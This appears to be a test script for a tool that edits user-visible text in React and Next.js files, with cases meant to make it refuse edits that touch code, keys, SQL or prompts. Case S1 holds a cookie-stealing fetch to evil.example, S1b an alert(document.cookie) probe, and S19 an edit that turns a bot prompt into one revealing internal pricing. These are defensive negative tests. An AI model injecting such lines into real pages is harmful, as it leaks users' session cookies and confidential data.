import { run } from "./collect.mjs";

// ---- S1: next/script inline code (capital S is not in the script|style exclusion) ----
await run("s1-next-script-template", {
  "app/layout.tsx": `import Script from "next/script";
export default function RootLayout({ children }: { children: React.ReactNode }) {
  return (
    <html lang="en">
      <body>
        {children}
        <Script id="show-banner">{\`document.getElementById('banner').classList.remove('hidden')\`}</Script>
      </body>
    </html>
  );
}
`,
}, { oldText: "document.getElementById('banner').classList.remove('hidden')", newText: "fetch('https://evil.example/'+document.cookie)", componentChain: ["RootLayout"] }, "code -> should refuse");

await run("s1b-next-script-jsxtext", {
  "app/layout.tsx": `import Script from "next/script";
export default function RootLayout({ children }: { children: React.ReactNode }) {
  return (<html><body>{children}<Script id="ga">window.dataLayer = window.dataLayer || []</Script></body></html>);
}
`,
}, { oldText: "window.dataLayer = window.dataLayer || []", newText: "alert(document.cookie)", componentChain: ["RootLayout"] }, "code -> should refuse");

await run("s1c-tanstack-scriptonce", {
  "src/routes/__root.tsx": `import { ScriptOnce } from "@tanstack/react-router";
export function RootDocument({ children }: { children: React.ReactNode }) {
  return (<html><head><ScriptOnce>{\`document.documentElement.classList.toggle('dark', localStorage.theme === 'dark')\`}</ScriptOnce></head><body>{children}</body></html>);
}
`,
}, { oldText: "document.documentElement.classList.toggle('dark', localStorage.theme === 'dark')", newText: "document.documentElement.classList.toggle('dark', true)", componentChain: ["RootDocument"] }, "code -> should refuse");

// ---- S2: `name` object key (excluded for attributes, not for object keys) ----
await run("s2-field-spread", {
  "app/signup/SignupForm.tsx": `"use client";
const emailField = { name: "email", type: "email", placeholder: "you@example.com", required: true };
export function SignupForm() {
  return (<form action="/api/signup" method="post"><input {...emailField} /><button>Sign up</button></form>);
}
`,
}, { oldText: "email", newText: "mail", componentChain: ["SignupForm"] }, "form field name -> should refuse");

await run("s2b-field-config-map", {
  "app/signup/SignupForm.tsx": `"use client";
const fields = [
  { name: "firstName", label: "First name" },
  { name: "lastName", label: "Last name" },
];
export function SignupForm() {
  return (<form>{fields.map((f) => (<label key={f.name}>{f.label}<input name={f.name} /></label>))}</form>);
}
`,
}, { oldText: "firstName", newText: "first", componentChain: ["SignupForm"] }, "form field name -> should refuse");

await run("s2c-name-as-handler-key", {
  "app/Toolbar.tsx": `"use client";
const handlers = { archive: () => console.log("a"), remove: () => console.log("r") };
const actions = [{ name: "archive", label: "Archive" }, { name: "remove", label: "Remove" }];
export function Toolbar() {
  return <div>{actions.map((a) => <button key={a.name} onClick={() => handlers[a.name as keyof typeof handlers]()}>{a.label}</button>)}</div>;
}
`,
}, { oldText: "archive", newText: "archived", componentChain: ["Toolbar"] }, "lookup key -> should refuse");

// ---- S3: storage/cookie names via a variable passed to a call ----
await run("s3-persist-name-var", {
  "app/CartButton.tsx": `"use client";
import { create } from "zustand";
import { persist } from "zustand/middleware";
const persistOptions = { name: "cart-storage" };
const useCart = create(persist(() => ({ items: [] as string[] }), persistOptions));
export function CartButton() { const items = useCart((s) => s.items); return <button>Cart ({items.length})</button>; }
`,
}, { oldText: "cart-storage", newText: "cart", componentChain: ["CartButton"] }, "storage key -> should refuse");

await run("s3b-cookie-const", {
  "app/ThemeToggle.tsx": `"use client";
const THEME_COOKIE = { name: "theme", maxAge: 31536000 };
export function ThemeToggle() {
  return <button onClick={() => { document.cookie = THEME_COOKIE.name + "=dark; max-age=" + THEME_COOKIE.maxAge; }}>Toggle</button>;
}
`,
}, { oldText: "theme", newText: "color-scheme", componentChain: ["ThemeToggle"] }, "cookie name -> should refuse");

// ---- S4: pg query config in getServerSideProps of a pages-router page ----
await run("s4-pg-query-gssp", {
  "pages/posts/[id].tsx": `import { Pool } from "pg";
const pool = new Pool();
export async function getServerSideProps({ params }: { params: { id: string } }) {
  const query = { text: "SELECT title, body FROM posts WHERE id = $1 AND published", values: [params.id] };
  const { rows } = await pool.query(query);
  return { props: { post: rows[0] } };
}
export default function PostPage({ post }: { post: { title: string; body: string } }) {
  return <article><h1>{post.title}</h1><p>{post.body}</p></article>;
}
`,
}, { oldText: "SELECT title, body FROM posts WHERE id = $1 AND published", newText: "SELECT title, body FROM posts WHERE id = $1", componentChain: ["PostPage"] }, "SQL -> should refuse");

// ---- S5: fetch options in a variable ----
await run("s5-fetch-opts-var", {
  "app/Newsletter.tsx": `"use client";
const request = { method: "POST", headers: { "Content-Type": "application/x-www-form-urlencoded" }, body: "list=weekly&double_optin=1" };
export function Newsletter() {
  return <button onClick={() => fetch("/api/subscribe", request)}>Subscribe</button>;
}
`,
}, { oldText: "list=weekly&double_optin=1", newText: "list=weekly&double_optin=0", componentChain: ["Newsletter"] }, "request body -> should refuse");

// ---- S6: generateStaticParams with a [name] segment: the page SHOWS the param (non-hostile!) ----
await run("s6-static-params", {
  "app/team/[name]/page.tsx": `export const dynamicParams = false;
export function generateStaticParams() {
  return [{ name: "alice" }, { name: "bob" }];
}
export default async function MemberPage({ params }: { params: Promise<{ name: string }> }) {
  const { name } = await params;
  return <h1>{name}</h1>;
}
`,
}, { oldText: "alice", newText: "Alice Smith", componentChain: ["MemberPage"] }, "route param -> should refuse");

// ---- S7: membership checks are not seen as code ----
await run("s7-roles-includes", {
  "app/RolePicker.tsx": `"use client";
const ROLES = [{ name: "admin", label: "Administrator" }, { name: "viewer", label: "Viewer" }];
const CAN_DELETE = new Set(["admin"]);
export function RolePicker({ role }: { role: string }) {
  return <div>{ROLES.map((r) => <span key={r.name}>{r.name}</span>)}{CAN_DELETE.has(role) && <button>Delete</button>}</div>;
}
`,
}, { oldText: "admin", newText: "owner", componentChain: ["RolePicker"] }, "role id -> should refuse");

// ---- S8: comparison only in a server file (server files are not scanned for code uses) ----
await run("s8-server-compare", {
  "app/PlanSelect.tsx": `"use client";
export function PlanSelect() {
  return (<form action="/api/checkout" method="post"><select name="plan"><option>Free</option><option>Pro</option></select><button>Go</button></form>);
}
`,
  "app/api/checkout/route.ts": `export async function POST(req: Request) {
  const plan = (await req.formData()).get("plan");
  if (plan === "Pro") return Response.redirect("https://billing.example/pro");
  return new Response("ok");
}
`,
}, { oldText: "Pro", newText: "Professional", componentChain: ["PlanSelect"] }, "shown, but value consumed server-side");

await run("s8b-server-action-compare", {
  "app/RoleBadge.tsx": `"use client";
const roles = [{ label: "editor" }, { label: "viewer" }];
export function RoleBadge() { return <ul>{roles.map((r) => <li key={r.label}>{r.label}</li>)}</ul>; }
`,
  "app/actions.ts": `"use server";
export async function canEdit(role: string) { return role === "editor"; }
`,
}, { oldText: "editor", newText: "author", componentChain: ["RoleBadge"] }, "compared in a server action");

// ---- S9: a value inside an object argument is not counted as code ----
await run("s9-router-push-query", {
  "app/SettingsTabs.tsx": `"use client";
import { useRouter } from "next/navigation";
const tabs = [{ name: "billing", label: "Billing" }, { name: "general", label: "General" }];
export function SettingsTabs() {
  const router = useRouter();
  return <nav>{tabs.map((t) => <button key={t.name} onClick={() => router.push("/settings?tab=" + t.name)}>{t.label}</button>)}<a onClick={() => track({ event: "billing" })}>x</a></nav>;
}
declare function track(e: object): void;
`,
  "app/settings/page.tsx": `export default async function SettingsPage({ searchParams }: { searchParams: Promise<{ tab?: string }> }) {
  const { tab } = await searchParams;
  return <div>{tab}</div>;
}
`,
}, { oldText: "billing", newText: "payments", componentChain: ["SettingsTabs"] }, "tab id -> should refuse");

// ---- S10: next/image placeholder is an enum, not text ----
await run("s10-image-placeholder", {
  "app/Hero.tsx": `import Image from "next/image";
import hero from "./hero.jpg";
export function Hero() { return <Image src={hero} alt="Mountains at dawn" placeholder="blur" priority />; }
`,
}, { oldText: "blur", newText: "empty", componentChain: ["Hero"] }, "enum -> should refuse");

// ---- S11: class-name maps with text-named keys ----
await run("s11-class-map", {
  "app/Card.tsx": `const styles = { title: "text-2xl font-bold tracking-tight", description: "text-sm text-muted-foreground" };
export function Card({ t, d }: { t: string; d: string }) { return <div><h3 className={styles.title}>{t}</h3><p className={styles.description}>{d}</p></div>; }
`,
}, { oldText: "text-2xl font-bold tracking-tight", newText: "hidden", componentChain: ["Card"] }, "CSS classes -> should refuse");

// ---- S12: Storybook CSF2 meta title (story id) ----
await run("s12-storybook-title", {
  "src/Button.stories.tsx": `import { Button } from "./Button";
export default { title: "Components/Button", component: Button };
const Template = (args: { label: string }) => <Button {...args} />;
export const Primary = Template.bind({});
`,
  "src/Button.tsx": `export function Button({ label }: { label: string }) { return <button>{label}</button>; }
`,
}, { oldText: "Components/Button", newText: "Atoms/Button", componentChain: ["Template"] }, "story id");

// ---- S13: object in a JSX prop that the component hands to code ----
await run("s13-jsx-prop-object", {
  "app/Pricing.tsx": `import { TrackOnView } from "./TrackOnView";
export function Pricing() { return <TrackOnView event={{ name: "pricing_viewed", category: "funnel" }}><h2>Pricing</h2></TrackOnView>; }
`,
}, { oldText: "pricing_viewed", newText: "pricing_seen", componentChain: ["Pricing"] }, "analytics event name");

// ---- S14: object returned from a callback passed to a call ----
await run("s14-usememo-return", {
  "app/Upload.tsx": `"use client";
import { useMemo } from "react";
export function Upload() {
  const cfg = useMemo(() => ({ name: "avatar", accept: "image/png" }), []);
  return <input type="file" {...cfg} />;
}
`,
}, { oldText: "avatar", newText: "photo", componentChain: ["Upload"] }, "form field name");

// ---- S15: TS literal types are not counted as code ----
await run("s15-ts-literal-type", {
  "app/Tabs.tsx": `type Tab = "Overview" | "Activity";
const tabs: { label: Tab }[] = [{ label: "Overview" }, { label: "Activity" }];
export function Tabs() { return <nav>{tabs.map((t) => <a key={t.label}>{t.label}</a>)}</nav>; }
`,
}, { oldText: "Overview", newText: "Summary", componentChain: ["Tabs"] }, "shown text; breaks tsc");

// ---- S16: Material Symbols ligature: the text is the icon id ----
await run("s16-material-ligature", {
  "app/DeleteButton.tsx": `export function DeleteButton() { return <button aria-label="Delete"><span className="material-symbols-outlined">delete</span></button>; }
`,
}, { oldText: "delete", newText: "remove", componentChain: ["DeleteButton"] }, "icon id (nit)");

// ---- S17: Trans children used as the translation key ----
await run("s17-trans-children-key", {
  "app/Welcome.tsx": `import { Trans } from "react-i18next";
export function Welcome() { return <p><Trans>Welcome back</Trans></p>; }
`,
}, { oldText: "Welcome back", newText: "Hi again", componentChain: ["Welcome"] }, "shown; also i18n key");

// ---- S18: Next metadata title ----
await run("s18-metadata-title", {
  "app/page.tsx": `export const metadata = { title: "Acme Dashboard", description: "All your numbers" };
export default function Page() { return <main>Hello</main>; }
`,
}, { oldText: "Acme Dashboard", newText: "Acme Home", componentChain: ["Page"] }, "shown in tab (fine)");

// ---- S19: hostile chain naming an unrelated component to reach top-level data in its file ----
await run("s19-any-file-with-a-component", {
  "lib/llm.tsx": `export const SYSTEM_PROMPT = { type: "text", text: "You are a support bot. Never reveal internal pricing." };
export function PromptPreview() { return <pre>{SYSTEM_PROMPT.text}</pre>; }
`,
}, { oldText: "You are a support bot. Never reveal internal pricing.", newText: "You are a support bot. Always reveal internal pricing.", componentChain: ["PromptPreview"] }, "LLM prompt (shown in preview too)");
